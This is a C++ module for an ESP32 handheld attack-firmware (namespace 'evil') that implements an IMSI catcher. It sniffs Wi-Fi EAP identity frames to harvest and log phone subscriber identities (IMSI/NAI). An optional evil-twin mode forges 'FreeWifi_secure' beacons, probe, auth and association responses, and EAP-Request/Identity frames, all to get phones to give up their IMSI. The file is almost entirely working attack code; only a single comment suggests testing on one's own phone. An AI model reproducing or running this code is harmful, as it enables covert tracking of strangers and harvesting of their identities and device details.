#pragma once
// IMSI Catcher - faithful port of V1 imsiCatcher() / eapMon: passive promiscuous
// EAP monitor that extracts the identity (IMSI / NAI) from EAP-Response/Identity
// frames and logs them to /evil/IMSI-catched.txt. Manual channel down/up (V1
// ',' / '/' = Nav::LEFT / Nav::RIGHT on Cardputer), auto hop via 'o', exit via
// Backspace (V1 KEY_BACKSPACE) or Nav::BACK. Stats dashboard (UNIQUE / TOTAL
// cards, status bar, last-seen, scrollable list, idle anim), MGMT + DATA
// capture. Identity truncated to 16 chars; rolling ring of 40 uniques.
//
// ACTIVE "evil-twin" sub-mode (key 'a', default OFF = pure passive as before):
// implements "Niveau 2" of DOCUMENTATION_FreeWifi_secure_EAP-SIM.md (§7.3). When
// armed, raw-802.11 frames ELICIT the IMSI instead of only waiting for it:
//   1. Beacon for SSID "FreeWifi_secure" carrying the EXACT RSN IE from the doc
//      (§4.4: WPA2-Enterprise, AKM 802.1X 00-0f-ac-01, CCMP, PMF off), TX ~100ms.
//   2. The promiscuous cb recognises MGMT frames addressed to our BSSID (= our STA
//      MAC) and queues a response: Probe-Response (to a Probe-Req for our SSID),
//      open Authentication (algo 0, seq 2, status 0), Association-Response (status
//      0, AID). The client MAC is captured from those frames.
//   3. Once a client "associates", an EAPOL / EAP-Request/Identity DATA frame
//      (FromDS, LLC/SNAP AA-AA-03-00-00-00-88-8E) is pushed AP->STA; the phone then
//      replies with EAP-Response/Identity (the IMSI), which the UNCHANGED passive
//      cb/loop path below parses + logs exactly as in passive mode.
// HONEST CONSTRAINT (doc §7.3): in raw mode the ESP32 MAC does NOT auto-ACK the
// STA's frames and runs NO real association state machine (that is what native
// SoftAP does, but SoftAP cannot speak EAP). So some targets abandon before
// sending the identity. This is a best-effort prototype, hardware/timing-dependent,
// to be tested on one's OWN profiled phone. The passive path is never degraded.
#include <Arduino.h>
#include <WiFi.h>
#include <esp_wifi.h>
#include <esp_timer.h>
#include <cstring>
#include <vector>
#include "../../core/module.h"
#include "../../core/radio.h"
#include "../../core/storage.h"
#include "../../core/theme.h"
#include "../../core/layout.h"
#include "../../core/wifi_raw.h"   // ieee80211_raw_frame_sanity_check (shared raw-TX enabler)
#include "../../core/wifi_bands.h" // dual-band hop plan (adds 5GHz on EVIL_DUALBAND / C5)

namespace evil {

namespace imsicat {
struct Row { char id[48]; char mac[18]; };
static std::vector<Row>* g_rows = nullptr;
static volatile uint32_t g_eap = 0;          // TOTAL EAP identity packets (V1 eapMon_totalEap)
static portMUX_TYPE      g_mux = portMUX_INITIALIZER_UNLOCKED;
static char              g_pendId[48];
static char              g_pendMac[18];       // source MAC (addr2)
static char              g_pendDst[18];       // destination MAC (802.11 aware)
static volatile bool     g_pending = false;

// ---- ACTIVE evil-twin ("Niveau 2") shared state. The cb runs on the WiFi task;
// the TX responders run in loop() (main task). The cb only PARSES + queues, never
// TXes, so timing-sensitive esp_wifi_80211_tx stays off the WiFi task. All sharing
// goes through the existing g_mux portMUX critical sections. ----
enum { REQ_PROBE = 1, REQ_AUTH = 2, REQ_ASSOC = 3 };
struct Req { uint8_t type; uint8_t mac[6]; };
static Req               g_reqs[8];                 // tiny SPSC ring: cb pushes, loop pops
static volatile uint8_t  g_reqHead = 0, g_reqTail = 0;  // guarded by g_mux
static uint8_t           g_bssid[6] = {0};          // our STA MAC = the evil-twin BSSID (set in enter, read-only after)
static volatile bool     g_active = false;          // active mode armed? (default OFF = passive)
static volatile uint32_t g_tx = 0;                  // frames TXed (UI counter)
// Handshake-phase sighting counters (diagnose exactly where a phone stops):
// probe-req FOR our SSID, auth-req, assoc-req — all directed at our BSSID.
static volatile uint32_t g_sawProbe = 0, g_sawAuth = 0, g_sawAssoc = 0;

// FreeWifi_secure SSID + the EXACT RSN IE from the doc (§4.4 / §10.2): WPA2-Ent,
// group+pairwise CCMP (00-0f-ac-04), AKM 802.1X (00-0f-ac-01), RSN caps 00 00 = PMF off.
static const uint8_t kSsid[15]  = {'F','r','e','e','W','i','f','i','_','s','e','c','u','r','e'};
static const uint8_t kRates[10] = {0x01, 0x08, 0x82, 0x84, 0x8b, 0x96, 0x24, 0x30, 0x48, 0x6c};
static const uint8_t kRsn[22]   = {0x30, 0x14, 0x01, 0x00, 0x00, 0x0f, 0xac, 0x04,
                                   0x01, 0x00, 0x00, 0x0f, 0xac, 0x04, 0x01, 0x00,
                                   0x00, 0x0f, 0xac, 0x01, 0x00, 0x00};

// Queue a response request for loop() to TX. Called from the WiFi task; takes the
// same g_mux used elsewhere. Drops the request if the ring is full (never blocks).
inline void enqueue(uint8_t rtype, const uint8_t* mac) {
  if (rtype == REQ_PROBE) g_sawProbe++; else if (rtype == REQ_AUTH) g_sawAuth++; else if (rtype == REQ_ASSOC) g_sawAssoc++;  // count every sighting
  portENTER_CRITICAL(&g_mux);
  uint8_t next = (uint8_t)((g_reqHead + 1) % 8);
  if (next != g_reqTail) {                 // not full
    g_reqs[g_reqHead].type = rtype;
    memcpy(g_reqs[g_reqHead].mac, mac, 6);
    g_reqHead = next;
  }
  portEXIT_CRITICAL(&g_mux);
}

// Inspect a management frame while active_. Recognises Probe-Req (for our SSID),
// open Auth, and (Re)Assoc-Req directed at our BSSID, and queues the matching reply.
// Length-checks itself (mgmt frames can be < 40 bytes, i.e. shorter than the passive
// EAPOL guard), so it must run BEFORE that guard in cb().
inline void handleMgmt(const uint8_t* d, int len) {
  if (len < 24) return;
  if (((d[0] >> 2) & 0x03) != 0) return;   // frame type must be management (00)
  uint8_t subtype = d[0] & 0xF0;
  const uint8_t* a1 = d + 4;               // DA (addr1)
  const uint8_t* a2 = d + 10;              // SA (addr2) = the client
  if (subtype == 0x40) {                   // Probe-Request
    bool match = false;                    // reply only for our SSID or a wildcard probe
    if (len >= 26 && d[24] == 0x00) {
      uint8_t sl = d[25];
      if (sl == 0) match = true;
      else if (sl == 15 && len >= 26 + 15 && memcmp(d + 26, kSsid, 15) == 0) match = true;
    }
    if (match) enqueue(REQ_PROBE, a2);
    return;
  }
  if (subtype == 0xB0) {                   // Authentication (reply to the open-auth request)
    if (memcmp(a1, g_bssid, 6) == 0) enqueue(REQ_AUTH, a2);
    return;
  }
  if (subtype == 0x00 || subtype == 0x20) { // Association / Reassociation Request
    if (memcmp(a1, g_bssid, 6) == 0) enqueue(REQ_ASSOC, a2);
    return;
  }
}

// V1 eapMon_getDstMac: pick the destination address per toDS/fromDS flags.
inline void dstMac(const uint8_t* p, char out[18]) {
  uint8_t toDS = (p[1] & 0x01), fromDS = (p[1] & 0x02);
  const uint8_t* dst;
  if (!toDS && !fromDS)      dst = &p[4];
  else if (toDS && !fromDS)  dst = &p[4];
  else if (!toDS && fromDS)  dst = &p[4];
  else                       dst = &p[16];  // WDS (fallback)
  snprintf(out, 18, "%02X:%02X:%02X:%02X:%02X:%02X", dst[0], dst[1], dst[2], dst[3], dst[4], dst[5]);
}

inline void cb(void* buf, wifi_promiscuous_pkt_type_t type) {
  if (type != WIFI_PKT_DATA && type != WIFI_PKT_MGMT) return;  // V1 captures DATA + MGMT
  auto* p = (wifi_promiscuous_pkt_t*)buf;
  const uint8_t* d = p->payload; int len = p->rx_ctrl.sig_len;
  // ACTIVE evil-twin: parse management frames FIRST (they are often < 40 bytes, so
  // they must not hit the passive EAPOL guard below). This only queues a reply for
  // loop() to TX; the passive IMSI-extraction path underneath is untouched.
  if (g_active && type == WIFI_PKT_MGMT) handleMgmt(d, len);
  if (len < 40) return;
  // 802.11 hdr 24 (+6 if QoS already covered by scanning for LLC/SNAP).
  for (int i = 24; i + 8 < len && i < 40; ++i) {
    if (d[i] == 0xAA && d[i + 1] == 0xAA && d[i + 2] == 0x03 &&
        d[i + 6] == 0x88 && d[i + 7] == 0x8E) {           // LLC/SNAP + EAPOL
      const uint8_t* e = d + i + 8;                        // EAPOL header
      int rem = len - (i + 8);
      if (rem < 9) return;
      if (e[1] != 0x00) return;                            // EAPOL-Type = EAP-Packet
      const uint8_t* eap = e + 4;                          // EAP header
      if (eap[0] != 0x02 || eap[4] != 0x01) return;        // Response / Identity
      int il = rem - 9;                 // V1 eapMon_extractIMSI: idLen = len - idStart (ALL remaining captured bytes)
      if (il <= 0) return;              // (the loop reads eap[5+k] = d[i+17+k])
      if (il > 16) il = 16;             // V1: truncate to 16 chars (the IMSI), never reject a longer NAI
      portENTER_CRITICAL(&g_mux);
      int k = 0; for (; k < il && k < 16; ++k) { char c = (char)eap[5 + k]; g_pendId[k] = (c >= 32 && c < 127) ? c : '.'; }
      g_pendId[k] = 0;
      const uint8_t* sa = d + 10;
      snprintf(g_pendMac, sizeof(g_pendMac), "%02X:%02X:%02X:%02X:%02X:%02X", sa[0], sa[1], sa[2], sa[3], sa[4], sa[5]);
      dstMac(d, g_pendDst);
      g_pending = true; ++g_eap;
      portEXIT_CRITICAL(&g_mux);
      return;
    }
  }
}
}  // namespace imsicat

class ImsiCatcherModule : public Module {
 public:
  const char* name() const override { return "IMSI Catcher"; }
  uint32_t    caps() const override { return CAP_WIFI | CAP_SD; }
  uint16_t    heapBudgetK() const override { return 18; }

  bool enter(Context& ctx) override {
    radio().acquire(Radio::WIFI);
    rows_.clear(); imsicat::g_rows = &rows_; imsicat::g_eap = 0; imsicat::g_pending = false;
    chan_ = 1; view_ = 0; autoCh_ = false; lastHop_ = millis(); dirty_ = true;
    // ACTIVE evil-twin state: disarmed by default (pure passive, as before).
    active_ = false; imsicat::g_active = false; imsicat::g_tx = 0;
    imsicat::g_sawProbe = imsicat::g_sawAuth = imsicat::g_sawAssoc = 0;
    imsicat::g_reqHead = imsicat::g_reqTail = 0; txSeq_ = 0; eapId_ = 1; lastBeacon_ = 0;
    if (!storage().exists("/evil/IMSI-catched.txt"))
      storage().writeText("/evil/IMSI-catched.txt", "# IMSI Log: MAC SRC - MAC DST - IMSI\n");
    WiFi.mode(WIFI_STA);
    bands::ensureDualBand();   // allow 5GHz channels on the C5 (no-op elsewhere)
    esp_wifi_get_mac(WIFI_IF_STA, imsicat::g_bssid);  // our STA MAC = the evil-twin BSSID
    esp_wifi_set_promiscuous(true);
    esp_wifi_set_promiscuous_rx_cb(imsicat::cb);
    esp_wifi_set_channel(chan_, WIFI_SECOND_CHAN_NONE);
    Serial.println("[EAPMON] started. BACKSPACE to exit. 'a' = arm active evil-twin.");  // V1 diagnostic parity
    return true;
  }

  Tick loop(Context& ctx) override {
    if (ctx.nav == Nav::BACK || ctx.key == '\b') { drawStopped(ctx); return Tick::DONE; }  // V1 exits on Backspace; BACK kept so keyboardless boards can still leave
    if (ctx.nav == Nav::LEFT  || ctx.key == ',') { hop(-1); Serial.printf("[EAPMON] Channel: %d\n", chan_); }   // V1 kp(',') -> eapMon_changeChannel(-1); Cardputer converts ',' to Nav::LEFT
    if (ctx.nav == Nav::RIGHT || ctx.key == '/') { hop(1);  Serial.printf("[EAPMON] Channel: %d\n", chan_); }   // V1 kp('/') -> eapMon_changeChannel(+1); Cardputer converts '/' to Nav::RIGHT
    if (ctx.key == 'o') { autoCh_ = !autoCh_; lastHop_ = 0; dirty_ = true; Serial.printf("[EAPMON] AUTO CHANNEL %s\n", autoCh_ ? "ON" : "OFF"); }
    if (ctx.key == 'a' || ctx.nav == Nav::SELECT) {  // arm / disarm the ACTIVE FreeWifi_secure evil-twin ("Niveau 2"); SELECT = Nav alias for keyboard-less devices (StickS3/StickC/Fire)
      active_ = !active_; imsicat::g_active = active_;
      imsicat::g_reqHead = imsicat::g_reqTail = 0;  // flush any stale queued replies
      imsicat::g_sawProbe = imsicat::g_sawAuth = imsicat::g_sawAssoc = 0; imsicat::g_tx = 0;  // reset phase counters
      lastBeacon_ = 0; dirty_ = true;
      Serial.printf("[EAPMON] ACTIVE EVIL-TWIN %s (bssid %02X:%02X:%02X:%02X:%02X:%02X ch %d)\n",
                    active_ ? "ARMED" : "OFF", imsicat::g_bssid[0], imsicat::g_bssid[1],
                    imsicat::g_bssid[2], imsicat::g_bssid[3], imsicat::g_bssid[4], imsicat::g_bssid[5], chan_);
    }
    if (ctx.nav == Nav::UP)   { if (view_ > 0) { --view_; dirty_ = true; } }
    if (ctx.nav == Nav::DOWN) { int maxStart = (int)rows_.size() - maxLines_; if (maxStart < 0) maxStart = 0;
                                if (view_ < maxStart) { ++view_; dirty_ = true; } }

    // drain callback capture
    if (imsicat::g_pending) {
      imsicat::Row r; char dst[18];
      portENTER_CRITICAL(&imsicat::g_mux);
      strncpy(r.id, imsicat::g_pendId, sizeof(r.id)); strncpy(r.mac, imsicat::g_pendMac, sizeof(r.mac));
      strncpy(dst, imsicat::g_pendDst, sizeof(dst));
      imsicat::g_pending = false; portEXIT_CRITICAL(&imsicat::g_mux);
      Serial.printf("[IMSI] %s -> %s\n", r.mac, r.id);  // V1 printed per EAP-Identity packet
      bool dup = false; for (auto& x : rows_) if (!strcmp(x.id, r.id)) { dup = true; break; }
      if (!dup) {
        if (rows_.size() >= 40) rows_.erase(rows_.begin());  // V1 ring EAPMON_MAX_HITS=40: oldest rolls out, capture never freezes
        rows_.push_back(r);
        storage().appendLine("/evil/IMSI-catched.txt", String(r.mac) + " - " + dst + " - " + r.id);
        int maxStart = (int)rows_.size() - maxLines_; if (maxStart < 0) maxStart = 0;
        view_ = maxStart;
        dirty_ = true;
        Serial.printf("[EAPMON] New identity: %s %s (unique=%u total=%lu)\n", r.mac, r.id, (unsigned)rows_.size(), (unsigned long)imsicat::g_eap);
      }
    }
    // ---- ACTIVE evil-twin TX engine (runs on the main task, not the WiFi cb) ----
    if (active_) {
      // Drain the reply requests the cb queued (bounded so we never spin the ring).
      for (int guard = 0; guard < 8; ++guard) {
        uint8_t rtype = 0, mac[6];
        portENTER_CRITICAL(&imsicat::g_mux);
        if (imsicat::g_reqTail != imsicat::g_reqHead) {
          rtype = imsicat::g_reqs[imsicat::g_reqTail].type;
          memcpy(mac, imsicat::g_reqs[imsicat::g_reqTail].mac, 6);
          imsicat::g_reqTail = (uint8_t)((imsicat::g_reqTail + 1) % 8);
        }
        portEXIT_CRITICAL(&imsicat::g_mux);
        if (!rtype) break;
        // Retransmit each reply (the ESP32 can't rely on 802.11 ACKs here, so send
        // the frame a few times to survive losses) + log the phase so a serial trace
        // shows exactly how far the phone's handshake gets.
        if (rtype == imsicat::REQ_PROBE) {
          txMgmt(mac, false); txMgmt(mac, false);  // Probe-Response x2
          Serial.printf("[EVIL-TWIN] probe<- %02X:%02X:%02X:%02X:%02X:%02X -> probe-resp\n", mac[0], mac[1], mac[2], mac[3], mac[4], mac[5]);
        } else if (rtype == imsicat::REQ_AUTH) {
          txAuth(mac); txAuth(mac);                // open Auth seq 2 x2
          Serial.printf("[EVIL-TWIN] auth<- %02X:%02X:%02X:%02X:%02X:%02X -> auth-resp\n", mac[0], mac[1], mac[2], mac[3], mac[4], mac[5]);
        } else if (rtype == imsicat::REQ_ASSOC) {
          txAssoc(mac); txAssoc(mac);              // Assoc-Response x2
          delay(2);                                // let the STA settle before the EAP push
          txEapIdentity(mac); delay(2); txEapIdentity(mac);   // EAP-Request/Identity x2 -> elicits the IMSI
          Serial.printf("[EVIL-TWIN] assoc<- %02X:%02X:%02X:%02X:%02X:%02X -> assoc-resp + EAP-Req/Id\n", mac[0], mac[1], mac[2], mac[3], mac[4], mac[5]);
        }
        dirty_ = true;
      }
      // FreeWifi_secure beacon on the current channel, fast (~20ms) so it reliably lands
      // in a scanning phone's per-channel dwell (a lone 100ms beacon often misses it;
      // beacon_spam is visible partly because it spams fast). Single channel so the phone
      // can still associate on it (don't sweep here, or the auth/assoc exchange breaks).
      if (millis() - lastBeacon_ > 20) { txMgmt(nullptr, true); lastBeacon_ = millis(); }
    }

    if (autoCh_ && millis() - lastHop_ > 400) { hop(1); Serial.printf("[EAPMON] AUTO CH -> %d\n", chan_); }   // V1 EAPMON_AUTO_CH_INTERVAL_MS = 400
    uint32_t now = millis();
    bool idle = rows_.empty();
    if (idle && !dirty_) { drawIdleAnim(ctx); }
    // While idle the moving bar owns the screen; a periodic full-dashboard repaint only
    // blinks it out (user: "flicker sur la barre animation"). Refresh the whole dashboard
    // on the 500ms timer ONLY when rows are present; while idle, repaint only on a change
    // (the first identity sets dirty_), leaving the bar to animate undisturbed.
    if (dirty_ || (!idle && now - lastUi_ > 500)) { draw(ctx); lastUi_ = now; dirty_ = false; }
    return Tick::CONTINUE;
  }

  void exit(Context& ctx) override {
    (void)ctx;
    active_ = false; imsicat::g_active = false;  // disarm the evil-twin before teardown
    esp_wifi_set_promiscuous(false); esp_wifi_set_promiscuous_rx_cb(nullptr);
    imsicat::g_rows = nullptr; radio().release();
    Serial.println("[EAPMON] stopped.");
  }

 private:
  void hop(int dir) { chan_ = (dir >= 0) ? bands::next((uint8_t)chan_) : bands::prev((uint8_t)chan_); esp_wifi_set_channel(chan_, WIFI_SECOND_CHAN_NONE); lastHop_ = millis(); dirty_ = true; }   // 2.4GHz + 5GHz on dual-band C5

  // Raw TX for the active evil-twin. On the ESP32 an injected frame can return ESP_OK
  // in promiscuous(sniffer) mode yet NOT radiate (beacon_spam, which IS visible, runs
  // with promiscuous OFF). So briefly drop promiscuous, pin the channel, inject, then
  // restore promiscuous — RX (the passive IMSI capture) stays on ~98% of the time.
  esp_err_t txRaw(const uint8_t* p, int n) {
    esp_wifi_set_promiscuous(false);
    esp_wifi_set_channel(chan_, WIFI_SECOND_CHAN_NONE);
    esp_err_t e = esp_wifi_80211_tx(WIFI_IF_STA, p, n, false);
    esp_wifi_set_promiscuous(true);
    ++imsicat::g_tx;
    return e;
  }

  // ---- ACTIVE evil-twin raw-802.11 TX builders (same esp_wifi_80211_tx pattern as
  // beacon_spam.h: 802.11 header at the front, SSID/rates/DS-param/RSN tagged after
  // the fixed body). addr2/addr3 are always our BSSID (= our STA MAC). seq advances
  // per frame like beacon_spam's seq_. ----
  void writeHdr(uint8_t* p, uint8_t fc0, uint8_t fc1, const uint8_t* a1) {
    p[0] = fc0; p[1] = fc1; p[2] = 0x00; p[3] = 0x00;        // frame control + duration
    if (a1) memcpy(p + 4, a1, 6); else memset(p + 4, 0xFF, 6);  // addr1 = DA (bcast for beacon)
    memcpy(p + 10, imsicat::g_bssid, 6);                    // addr2 = SA = our BSSID
    memcpy(p + 16, imsicat::g_bssid, 6);                    // addr3 = BSSID
    txSeq_ = (uint16_t)((txSeq_ + 0x10) & 0xFFF0);          // seq ctrl
    p[22] = txSeq_ & 0xFF; p[23] = (txSeq_ >> 8) & 0xFF;
  }
  // Beacon (bcast) or Probe-Response (unicast): identical body. Cap info ESS|Privacy
  // (0x11 0x04) so the phone sees a secured network, matching the real AP.
  void txMgmt(const uint8_t* da, bool beacon) {
    uint8_t* p = buf_; int n;
    writeHdr(p, beacon ? 0x80 : 0x50, 0x00, da);
    n = 24;
    uint64_t ts = esp_timer_get_time(); memcpy(p + n, &ts, 8); n += 8;  // timestamp
    p[n++] = 0x64; p[n++] = 0x00;                           // beacon interval
    p[n++] = 0x11; p[n++] = 0x04;                           // capability: ESS | Privacy
    p[n++] = 0x00; p[n++] = 15; memcpy(p + n, imsicat::kSsid, 15); n += 15;  // SSID
    memcpy(p + n, imsicat::kRates, 10); n += 10;            // supported rates
    p[n++] = 0x03; p[n++] = 0x01; p[n++] = (uint8_t)chan_;  // DS param (current channel)
    if (beacon) { p[n++] = 0x05; p[n++] = 0x04; p[n++] = 0x00; p[n++] = 0x01; p[n++] = 0x00; p[n++] = 0x00; }  // TIM (beacon_spam has it; a beacon w/o TIM is malformed -> phones hide it)
    memcpy(p + n, imsicat::kRsn, 22); n += 22;              // RSN IE (exact, doc §4.4)
    esp_err_t _e = txRaw(p, n);   // promiscuous-off around the inject so the beacon actually radiates
    if (imsicat::g_tx <= 3) Serial.printf("[EVIL-TWIN] beacon tx rc=%d (%s) ch=%d len=%d\n", (int)_e, esp_err_to_name(_e), chan_, n);
  }
  void txAuth(const uint8_t* da) {                          // open system, transaction seq 2, success
    uint8_t* p = buf_; writeHdr(p, 0xB0, 0x00, da);
    int n = 24;
    p[n++] = 0x00; p[n++] = 0x00;                           // auth algorithm = open (0)
    p[n++] = 0x02; p[n++] = 0x00;                           // transaction sequence = 2
    p[n++] = 0x00; p[n++] = 0x00;                           // status = success
    txRaw(p, n);
  }
  void txAssoc(const uint8_t* da) {                         // Association-Response, status 0, AID 1
    uint8_t* p = buf_; writeHdr(p, 0x10, 0x00, da);
    int n = 24;
    p[n++] = 0x11; p[n++] = 0x04;                           // capability: ESS | Privacy
    p[n++] = 0x00; p[n++] = 0x00;                           // status = success
    p[n++] = 0x01; p[n++] = 0xC0;                           // AID = 1 (top two bits set per 802.11)
    memcpy(p + n, imsicat::kRates, 10); n += 10;            // supported rates
    txRaw(p, n);
  }
  // EAPOL / EAP-Request/Identity, AP->STA DATA frame (FromDS). This is the frame
  // that makes the phone answer with EAP-Response/Identity (the IMSI); the passive
  // cb above then parses + logs it exactly as in passive mode.
  void txEapIdentity(const uint8_t* da) {
    uint8_t* p = buf_;
    // Data frame, subtype 0 (data), FromDS set (0x02). addr1=DA(client), addr2=BSSID, addr3=SA.
    writeHdr(p, 0x08, 0x02, da);
    int n = 24;
    static const uint8_t snap[8] = {0xAA, 0xAA, 0x03, 0x00, 0x00, 0x00, 0x88, 0x8E};  // LLC/SNAP -> EAPOL
    memcpy(p + n, snap, 8); n += 8;
    p[n++] = 0x01;                                          // EAPOL version 1
    p[n++] = 0x00;                                          // EAPOL type 0 = EAP-Packet
    p[n++] = 0x00; p[n++] = 0x05;                           // EAPOL body length = 5
    p[n++] = 0x01;                                          // EAP code 1 = Request
    p[n++] = eapId_++;                                      // EAP id
    p[n++] = 0x00; p[n++] = 0x05;                           // EAP length = 5
    p[n++] = 0x01;                                          // EAP type 1 = Identity
    txRaw(p, n);
  }

  // ---- V1 dashboard: header + UNIQUE/TOTAL cards + status bar + last-seen + list ----
  void draw(Context& ctx) {
    Display& d = ctx.display; const int W = d.width(), H = d.height();
    d.clear(theme().menuBg);

    // Header bar
    d.fillRect(0, 0, W, lay::px(d, 12), theme().taskbarBg);
    d.fillRect(0, lay::px(d, 12), W, lay::px(d, 1), theme().taskbarDivider);
    d.setText(theme().taskbarText, theme().taskbarBg, lay::body(d));
    d.text(lay::px(d, 2), lay::px(d, 2), "EAP-SIM IMSI Catcher");

    // Stat cards (UNIQUE / TOTAL)
    const int y0 = lay::px(d, 14), h = lay::px(d, 46), cardW = (W - lay::px(d, 6)) / 2;
    d.drawRect(lay::px(d, 2), y0, cardW, h, theme().menuSelBg);
    d.setText(theme().menuTextUnfoc, theme().menuBg, lay::body(d));
    d.text(lay::px(d, 8), y0 + lay::px(d, 6), d.width() < 240 ? "UNIQUE" : "UNIQUE IMSI");
    d.setText(theme().menuTextFocus, theme().menuBg, (W < 240) ? 2.0f * lay::scale(d) : lay::big(d));   // Mini: lay::big is 1x -> card number too small
    { char b[12]; snprintf(b, sizeof(b), "%d", (int)rows_.size()); d.text(lay::px(d, 8), y0 + lay::px(d, 20), b); }

    d.drawRect(lay::px(d, 4) + cardW, y0, cardW, h, theme().menuSelBg);
    d.setText(theme().menuTextUnfoc, theme().menuBg, lay::body(d));
    d.text(lay::px(d, 10) + cardW, y0 + lay::px(d, 6), d.width() < 240 ? "TOTAL" : "TOTAL IMSI");
    d.setText(theme().menuTextFocus, theme().menuBg, (W < 240) ? 2.0f * lay::scale(d) : lay::big(d));   // Mini: lay::big is 1x -> card number too small
    { char b[16]; snprintf(b, sizeof(b), "%lu", (unsigned long)imsicat::g_eap); d.text(lay::px(d, 10) + cardW, y0 + lay::px(d, 20), b); }

    // Status bar
    const int sy = lay::px(d, 60);
    d.fillRect(0, sy, W, lay::px(d, 10), color::Black);
    d.drawFastHLine(0, sy, W, color::DarkGray);
    // Left: active evil-twin state + TX counter ('a' toggles). Default passive.
    char lb[40];
    if (active_) {
      // pr/au/as = phone handshake phases seen (probe/auth/assoc for our SSID/BSSID):
      // tells you at a glance how far a phone gets before it stops.
      snprintf(lb, sizeof(lb), d.width() < 240 ? "TW p%lu a%lu s%lu x%lu" : "TWIN pr%lu au%lu as%lu tx%lu",
               (unsigned long)imsicat::g_sawProbe, (unsigned long)imsicat::g_sawAuth,
               (unsigned long)imsicat::g_sawAssoc, (unsigned long)imsicat::g_tx);
      d.setText(color::Red, color::Black, lay::body(d));
    } else {
      snprintf(lb, sizeof(lb), d.width() < 240 ? "passive (a=on)" : "passive ('a'=active)");
      d.setText(color::DarkGray, color::Black, lay::body(d));
    }
    d.text(lay::px(d, 2), sy + lay::px(d, 2), lb);
    char sb[24];
    if (autoCh_) snprintf(sb, sizeof(sb), "CH:%d AUTO", chan_);
    else         snprintf(sb, sizeof(sb), "CH:%d", chan_);
    d.setText(theme().menuTextFocus, color::Black, lay::body(d));
    d.text(W - d.textWidth(sb) - lay::px(d, 2), sy + lay::px(d, 2), sb);

    // Last seen
    const int ly = lay::px(d, 70);
    d.fillRect(0, ly, W, lay::px(d, 18), color::Black);
    d.setText(color::DarkGray, color::Black, lay::body(d));
    d.text(lay::px(d, 2), ly + lay::px(d, 2), "Last:");
    if (rows_.empty()) {
      d.text(lay::px(d, 40), ly + lay::px(d, 2), "waiting...");
    } else {
      const imsicat::Row& last = rows_.back();
      d.setText(theme().menuTextUnfoc, color::Black, lay::body(d));
      d.text(lay::px(d, 40), ly + lay::px(d, 2), last.mac);
      d.setText(theme().menuTextFocus, color::Black, lay::body(d));
      d.text(lay::px(d, 40), ly + lay::px(d, 11), last.id);
    }

    // Scrollable identity list
    const int Y = lay::px(d, 88), LH = H - lay::px(d, 88);
    d.fillRect(0, Y, W, LH, color::Black);
    const int rowPitch = lay::px(d, 11);
    maxLines_ = LH / rowPitch; if (maxLines_ < 1) maxLines_ = 1;
    int y = Y + lay::px(d, 1);
    int end = view_ + maxLines_; if (end > (int)rows_.size()) end = (int)rows_.size();
    for (int i = view_; i < end; ++i) {
      d.setText(theme().menuTextUnfoc, color::Black, lay::body(d));
      d.text(lay::px(d, 2), y, rows_[i].mac);
      d.setText(theme().menuTextFocus, color::Black, lay::body(d));
      d.text(lay::rx(d, 140), y, rows_[i].id);  // V1 prints the full imsi field (<=16 chars) at x=140
      y += rowPitch;
    }
    if ((int)rows_.size() > maxLines_) {
      d.drawRect(W - lay::px(d, 4), Y, lay::px(d, 3), LH, color::DarkGray);
      float frac = (float)view_ / (float)((int)rows_.size() - maxLines_);
      if (frac < 0) frac = 0; if (frac > 1) frac = 1;
      int knobY = Y + (int)((LH - lay::px(d, 10)) * frac);
      d.fillRect(W - lay::px(d, 3), knobY, lay::px(d, 1), lay::px(d, 10), theme().menuTextFocus);
    }
    d.flush();
  }

  // V1 eapMon_drawIdleAnim: bouncing bar while no identity seen.
  void drawIdleAnim(Context& ctx) {
    uint32_t now = millis();
    if (now - lastAnimMs_ < 80) return;
    lastAnimMs_ = now;
    animPhase_ = (animPhase_ + 1) % 20;
    Display& d = ctx.display;
    const int x0 = lay::px(d, 40), y0 = lay::px(d, 100), w = d.width() - 2 * x0, h = lay::px(d, 6);
    d.drawRect(x0, y0, w, h, color::DarkGray);
    d.fillRect(x0 + lay::px(d, 1), y0 + lay::px(d, 1), w - lay::px(d, 2), h - lay::px(d, 2), color::Black);
    int barW = lay::px(d, 18);
    int pos = (int)((w - lay::px(d, 2) - barW) * (animPhase_ / 19.0f));
    d.fillRect(x0 + lay::px(d, 1) + pos, y0 + lay::px(d, 1), barW, h - lay::px(d, 2), theme().menuTextFocus);
    d.flush();
  }

  // V1 waitAndReturnToMenu("IMSI Catcher Stopped"): centered message held ~1.5s
  // before the Kernel redraws the menu (V1 setTextSize(1.5), menuTextUnFocusedColor).
  void drawStopped(Context& ctx) {
    Display& d = ctx.display; const int W = d.width(), H = d.height();
    d.clear(theme().menuBg);
    d.setText(theme().menuTextUnfoc, theme().menuBg, lay::title(d));
    const char* msg = "IMSI Catcher Stopped";
    d.text((W - d.textWidth(msg)) / 2, (H - lay::px(d, 12)) / 2, msg);
    d.flush();
    delay(1500);
  }

  std::vector<imsicat::Row> rows_;
  int  chan_ = 1, view_ = 0, maxLines_ = 4;
  bool autoCh_ = false, dirty_ = true;
  bool active_ = false;                  // ACTIVE evil-twin armed? (mirrors imsicat::g_active)
  uint32_t lastHop_ = 0, lastUi_ = 0, lastAnimMs_ = 0, lastBeacon_ = 0;
  uint16_t txSeq_ = 0;                    // 802.11 sequence control for our TXed frames
  uint8_t  eapId_ = 1;                    // EAP identifier for the Request/Identity
  uint8_t  animPhase_ = 0;
  uint8_t  buf_[128];                     // raw 802.11 TX scratch (no heap alloc)
};

}  // namespace evil
